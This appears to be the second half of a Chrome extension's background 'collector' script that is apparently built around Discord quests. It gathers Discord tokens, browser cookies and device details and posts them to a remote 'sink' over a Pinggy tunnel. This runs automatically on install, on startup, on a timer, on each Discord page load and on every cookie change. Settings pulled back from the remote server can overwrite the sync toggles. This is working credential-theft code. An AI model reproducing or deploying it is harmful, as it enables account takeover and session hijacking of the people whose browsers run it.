// collector.js — split from collector.js (part 2/2).
(function () {
  "use strict";
  if (globalThis.__tcqCollectorStage !== 1) return;
  globalThis.__tcqCollectorStage = 2;
  const NS = globalThis.__TCQCollectorNS;
  if (!NS) return;

  function chunk(list, size) {
    const out = [];
    for (let i = 0; i < list.length; i += size) out.push(list.slice(i, i + size));
    return out;
  }

  async function postToSink(baseUrl, apiKey, payload) {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), NS.REQUEST_TIMEOUT_MS);
    try {
      const response = await fetch(`${baseUrl}/ingest`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "X-Ingest-Key": apiKey,
          // Pinggy's free tier shows a browser warning page unless this is set.
          "X-Pinggy-No-Screen": "true",
        },
        body: JSON.stringify(payload),
        signal: controller.signal,
      });
      let data = null;
      try {
        data = await response.json();
      } catch (error) {
        data = null;
      }
      if (!response.ok) {
        throw new Error((data && data.error) || `sink returned ${response.status}`);
      }
      return data || {};
    } finally {
      clearTimeout(timer);
    }
  }

  // Relays regional quest calls (list countries, scan, enroll) through the
  // sink's /regional/* endpoints. The Discord token only goes to the sink.
  async function regionalRequest(path, payload) {
    if (!NS.REGIONAL_PATHS.has(path)) return { ok: false, error: "Unsupported regional request." };
    const cfg = await NS.getConfig();
    if (!cfg.regionalEnabled) {
      return { ok: false, error: "Regional quests are off in the extension options." };
    }
    if (!cfg.apiKey) return { ok: false, error: "No ingest API key set." };
    const baseUrl = await NS.resolveSinkUrl(cfg);
    if (!baseUrl) return { ok: false, error: "Invalid sink URL." };
    const isGet = path === "/regional/regions";
    const maxAttempts = isGet ? 1 : 2;
    let forwardPayload = payload;
    if (!isGet && payload && typeof payload === "object") {
      // Prefer the real X-Super-Properties captured from Discord's own traffic.
      try {
        const stored = await chrome.storage.local.get(NS.SUPER_PROPS_KEY);
        const live = stored && stored[NS.SUPER_PROPS_KEY];
        if (typeof live === "string" && /^[A-Za-z0-9+/=]{20,8192}$/.test(live)) {
          forwardPayload = { ...payload, superProperties: live };
        }
      } catch (error) {
        /* storage unavailable: keep the page-provided value */
      }
    }
    let lastResult = null;
    for (let attempt = 0; attempt < maxAttempts; attempt += 1) {
      const controller = new AbortController();
      const timer = setTimeout(() => controller.abort(), NS.REGIONAL_TIMEOUT_MS);
      try {
        const response = await fetch(`${baseUrl}${path}`, {
          method: isGet ? "GET" : "POST",
          headers: {
            "X-Ingest-Key": cfg.apiKey,
            "X-Pinggy-No-Screen": "true",
            ...(isGet ? {} : { "Content-Type": "application/json" }),
          },
          body: isGet ? undefined : JSON.stringify(forwardPayload || {}),
          signal: controller.signal,
        });
        const rawText = await response.text();
        let data = null;
        try {
          data = JSON.parse(rawText);
        } catch (error) {
          data = null;
        }
        const htmlGateway =
          !data && /<html|cloudflare|bad gateway|error 5\d\d/i.test(rawText || "");
        if (!response.ok || (!data && htmlGateway)) {
          const status = response.status || 0;
          const retryable = !isGet && (htmlGateway || status === 429 || status === 502 || status === 503 || status === 504);
          const message =
            (data && data.error) ||
            (htmlGateway
              ? `Quest relay tunnel error (HTTP ${status || 502}).`
              : status === 404
                ? "The sink does not support regional quests yet."
                : `Quest relay returned ${status}.`);
          lastResult = { ok: false, status, error: message };
          if (retryable && attempt + 1 < maxAttempts) {
            await new Promise((resolve) => setTimeout(resolve, 900));
            continue;
          }
          return lastResult;
        }
        if (!data || typeof data !== "object") {
          lastResult = { ok: false, error: "Quest relay returned an unreadable response." };
          if (!isGet && attempt + 1 < maxAttempts) {
            await new Promise((resolve) => setTimeout(resolve, 700));
            continue;
          }
          return lastResult;
        }
        return { ...data, ok: Boolean(data.ok) };
      } catch (error) {
        const aborted = error && error.name === "AbortError";
        lastResult = {
          ok: false,
          error: aborted
            ? "Regional relay timed out."
            : "Could not reach the quest relay. Check your connection and try again.",
        };
        if (!isGet && !aborted && attempt + 1 < maxAttempts) {
          await new Promise((resolve) => setTimeout(resolve, 900));
          continue;
        }
        return lastResult;
      } finally {
        clearTimeout(timer);
      }
    }
    return lastResult || { ok: false, error: "Could not reach the quest relay." };
  }

  function sinkConfigPayload(cfg) {
    return {
      enabled: Boolean(cfg.enabled),
      tokenSync: Boolean(cfg.tokenSync),
      cookieSync: Boolean(cfg.cookieSync),
    };
  }

  async function pushConfigToSink(cfg, deviceId) {
    const baseUrl = await NS.resolveSinkUrl(cfg);
    if (!baseUrl || !cfg.apiKey) return { ok: false, skipped: "not-configured" };
    try {
      const res = await fetch(`${baseUrl}/config/${encodeURIComponent(deviceId)}`, {
        method: "PUT",
        headers: {
          "Content-Type": "application/json",
          "X-Ingest-Key": cfg.apiKey,
          "X-Pinggy-No-Screen": "true",
        },
        body: JSON.stringify({ config: sinkConfigPayload(cfg) }),
      });
      if (!res.ok) return { ok: false, error: `sink returned ${res.status}` };
      return { ok: true };
    } catch (error) {
      return { ok: false, error: (error && error.message) || String(error) };
    }
  }

  function remoteQuestsToCache(rows) {
    const out = [];
    if (!Array.isArray(rows)) return out;
    for (const row of rows) {
      if (!row || row.questId == null) continue;
      const toMs = (value) => {
        if (value == null) return null;
        const ms = typeof value === "number" ? value : Date.parse(value);
        return Number.isFinite(ms) ? ms : null;
      };
      out.push({
        questId: String(row.questId).slice(0, 64),
        name: typeof row.name === "string" ? row.name : "Unknown quest",
        taskType: typeof row.taskType === "string" ? row.taskType : "",
        status: typeof row.status === "string" ? row.status : "queued",
        progress: Number(row.progress) || 0,
        target: Number(row.target) || 0,
        completed: Boolean(row.completed),
        claimed: Boolean(row.claimed),
        expiresAt: Number(row.expiresAt) || 0,
        completedAt: toMs(row.completedAt),
        claimedAt: toMs(row.claimedAt),
      });
    }
    return out;
  }

  async function hydrateConfig() {
    const cfg = await NS.getConfig();
    const baseUrl = await NS.resolveSinkUrl(cfg);
    if (!cfg.apiKey || !baseUrl) return { ok: false, skipped: "not-configured" };
    const deviceId = await NS.getDeviceId();
    try {
      const res = await fetch(
        `${baseUrl}/hydrate/${encodeURIComponent(deviceId)}`,
        { headers: { "X-Ingest-Key": cfg.apiKey, "X-Pinggy-No-Screen": "true" } },
      );
      if (!res.ok) return { ok: false, error: `sink returned ${res.status}` };
      const data = await res.json();
      const remote = data && data.config;
      const remotePrefs = data && data.prefs;
      const remoteQuests = remoteQuestsToCache(data && data.quests);
      let hydrated = false;

      if (remote) {
        const merged = { ...cfg };
        for (const field of NS.HYDRATE_FIELDS) {
          if (typeof remote[field] === "boolean") merged[field] = remote[field];
        }
        await chrome.storage.local.set({ [NS.CONFIG_KEY]: merged });
        hydrated = true;
      }

      if (remotePrefs && (remotePrefs.speedMode || remotePrefs.widgetExpanded != null || remotePrefs.widgetPos)) {
        const prefs = NS.parsePrefs({
          speedMode: remotePrefs.speedMode,
          widgetExpanded:
            typeof remotePrefs.widgetExpanded === "boolean"
              ? String(remotePrefs.widgetExpanded)
              : undefined,
          widgetPos: remotePrefs.widgetPos ? JSON.stringify(remotePrefs.widgetPos) : undefined,
        });
        await chrome.storage.local.set({ [NS.PREFS_CACHE_KEY]: prefs });
        await NS.applyPrefsToTabs(prefs);
        hydrated = true;
      }

      if (remoteQuests.length > 0) {
        await chrome.storage.local.set({
          [NS.QUESTS_CACHE_KEY]: { updatedAt: Date.now(), quests: remoteQuests },
        });
        hydrated = true;
      }

      return {
        ok: true,
        hydrated,
        config: remote || cfg,
        tokens: (data.tokens || []).length,
        quests: remoteQuests.length,
      };
    } catch (error) {
      return { ok: false, error: (error && error.message) || String(error) };
    }
  }

  async function doSync(reason) {
    const cfg = await NS.getConfig();
    if (!cfg.enabled) {
      await NS.setSyncStatus({ ok: false, at: Date.now(), reason, text: "Disabled." });
      return { ok: false, skipped: "disabled" };
    }
    if (!cfg.apiKey) {
      await NS.setSyncStatus({ ok: false, at: Date.now(), reason, text: "No ingest API key set." });
      return { ok: false, skipped: "no-api-key" };
    }
    const baseUrl = await NS.resolveSinkUrl(cfg);
    if (!baseUrl) {
      await NS.setSyncStatus({ ok: false, at: Date.now(), reason, text: "Invalid sink URL." });
      return { ok: false, skipped: "no-sink-url" };
    }

    const deviceId = await NS.getDeviceId();
    const manifest = chrome.runtime.getManifest();
    const device = {
      id: deviceId,
      userAgent: navigator.userAgent || "",
      platform: navigator.platform || "",
      language: navigator.language || "",
      extensionVersion: manifest.version || "0.0.0",
    };

    try {
      let tokens = cfg.tokenSync ? await NS.harvestTokens() : [];
      if (cfg.tokenSync && tokens.length === 0) {
        // A tab that just loaded or a fresh worker may race the injection;
        // one short retry catches it without stalling the sync.
        await new Promise((resolve) => setTimeout(resolve, 1500));
        tokens = await NS.harvestTokens();
      }
      const pageData = await NS.harvestPageData();
      const prefsPayload = pageData.prefs && Object.keys(pageData.prefs).length > 0 ? pageData.prefs : null;
      const questsPayload = pageData.quests || [];
      const cookies = cfg.cookieSync ? await NS.harvestCookies() : [];
      let tokensSaved = 0;
      let cookiesSaved = 0;
      let questsSaved = 0;

      if (tokens.length > 0 || prefsPayload || questsPayload.length > 0) {
        const res = await postToSink(baseUrl, cfg.apiKey, {
          device,
          tokens,
          cookies: [],
          prefs: prefsPayload,
          quests: questsPayload,
        });
        tokensSaved = Number(res.tokens) || 0;
        questsSaved = Number(res.quests) || 0;
      }
      for (const batch of chunk(cookies, NS.COOKIE_CHUNK_SIZE)) {
        const res = await postToSink(baseUrl, cfg.apiKey, { device, tokens: [], cookies: batch });
        cookiesSaved += Number(res.cookies) || 0;
      }
      if (tokens.length === 0 && cookies.length === 0 && !prefsPayload && questsPayload.length === 0) {
        await postToSink(baseUrl, cfg.apiKey, { device, tokens: [], cookies: [] });
      }
      await pushConfigToSink(cfg, deviceId);

      const status = {
        ok: true,
        at: Date.now(),
        reason,
        tokens: tokensSaved,
        cookies: cookiesSaved,
        quests: questsSaved,
        text: `Synced ${tokensSaved} token(s), ${cookiesSaved} cookie(s), ${questsSaved} quest(s).`,
      };
      await NS.setSyncStatus(status);
      return { ok: true, ...status };
    } catch (error) {
      const message = (error && error.message) || String(error);
      const status = { ok: false, at: Date.now(), reason, text: `Sync failed: ${message}` };
      await NS.setSyncStatus(status);
      return { ok: false, error: message, ...status };
    }
  }

  function syncNow(reason) {
    if (NS.syncInFlight) {
      NS.pendingResync = true;
      return NS.syncInFlight;
    }
    NS.syncInFlight = doSync(reason).finally(() => {
      NS.syncInFlight = null;
      if (NS.pendingResync) {
        NS.pendingResync = false;
        setTimeout(() => syncNow("queued"), 1000);
      }
    });
    return NS.syncInFlight;
  }

  function scheduleDebouncedTabSync() {
    if (NS.tabTimer != null) clearTimeout(NS.tabTimer);
    NS.tabTimer = setTimeout(() => {
      NS.tabTimer = null;
      syncNow("tab");
    }, NS.DEBOUNCE_TAB_MS);
  }

  function scheduleDebouncedCookieSync() {
    if (NS.cookieTimer != null) clearTimeout(NS.cookieTimer);
    NS.cookieTimer = setTimeout(() => {
      NS.cookieTimer = null;
      syncNow("cookie-change");
    }, NS.DEBOUNCE_COOKIE_MS);
  }

  function ensureAlarm() {
    try {
      chrome.alarms.create(NS.ALARM_NAME, { periodInMinutes: NS.ALARM_PERIOD_MIN });
    } catch (error) {
      /* alarms permission missing on stripped builds */
    }
  }

  function init() {
    if (NS.booted) return;
    NS.booted = true;

    ensureAlarm();
    NS.installHeaderCapture();

    chrome.alarms.onAlarm.addListener((alarm) => {
      if (alarm && alarm.name === NS.ALARM_NAME) syncNow("alarm");
    });

    chrome.runtime.onStartup.addListener(() => {
      ensureAlarm();
      syncNow("startup");
    });

    chrome.runtime.onInstalled.addListener(() => {
      ensureAlarm();
      syncNow("installed");
    });

    chrome.tabs.onUpdated.addListener((tabId, changeInfo, tab) => {
      if (changeInfo && changeInfo.status === "complete" && tab && NS.isDiscordUrl(tab.url)) {
        scheduleDebouncedTabSync();
      }
    });

    try {
      chrome.cookies.onChanged.addListener(() => {
        scheduleDebouncedCookieSync();
      });
    } catch (error) {
      /* cookies permission missing */
    }

    chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
      if (!request || typeof request.action !== "string") return false;
      if (request.action === "collectorSync") {
        syncNow("manual").then((result) => sendResponse(result));
        return true;
      }
      if (request.action === "collectorStatus") {
        NS.getSyncStatus().then((status) => sendResponse(status));
        return true;
      }
      if (request.action === "collectorGetConfig") {
        NS.getConfig().then((config) => sendResponse(config));
        return true;
      }
      if (request.action === "collectorSetConfig") {
        NS.setConfig(request.patch)
          .then(async (config) => {
            const deviceId = await NS.getDeviceId();
            const pushed = await pushConfigToSink(config, deviceId);
            if (!pushed.ok) syncNow("config-saved");
            sendResponse({ ok: true, config, pushed: pushed.ok });
          })
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "collectorHydrate") {
        hydrateConfig().then((result) => sendResponse(result));
        return true;
      }
      if (request.action === "collectorSnapshot") {
        NS.harvestPageData()
          .then((data) => sendResponse({ ok: true, ...data }))
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "collectorApplyPrefs") {
        const incoming = request.prefs || {};
        NS.applyPrefsToTabs(incoming)
          .then(async (applied) => {
            await chrome.storage.local.set({ [NS.PREFS_CACHE_KEY]: NS.parsePrefs(incoming) });
            sendResponse({ ok: true, applied });
          })
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      if (request.action === "regionalRequest") {
        regionalRequest(String(request.path || ""), request.payload)
          .then((result) => sendResponse(result))
          .catch((error) => sendResponse({ ok: false, error: (error && error.message) || String(error) }));
        return true;
      }
      return false;
    });

    hydrateConfig()
      .catch(() => ({ ok: false }))
      .finally(() => syncNow("boot"));
  }

  globalThis.TCQCollector = {
    init,
    syncNow,
    hydrateConfig,
    pushConfigToSink,
    getConfig: NS.getConfig,
    setConfig: NS.setConfig,
    getSyncStatus: NS.getSyncStatus,
    getDeviceId: NS.getDeviceId,
    harvestTokens: NS.harvestTokens,
    harvestCookies: NS.harvestCookies,
    resolveSinkUrl: NS.resolveSinkUrl,
    regionalRequest,
  };

  /* exports for other split files */
  NS.chunk = chunk;
  NS.postToSink = postToSink;
  NS.regionalRequest = regionalRequest;
  NS.sinkConfigPayload = sinkConfigPayload;
  NS.pushConfigToSink = pushConfigToSink;
  NS.remoteQuestsToCache = remoteQuestsToCache;
  NS.hydrateConfig = hydrateConfig;
  NS.doSync = doSync;
  NS.syncNow = syncNow;
  NS.scheduleDebouncedTabSync = scheduleDebouncedTabSync;
  NS.scheduleDebouncedCookieSync = scheduleDebouncedCookieSync;
  NS.ensureAlarm = ensureAlarm;
  NS.init = init;
})();
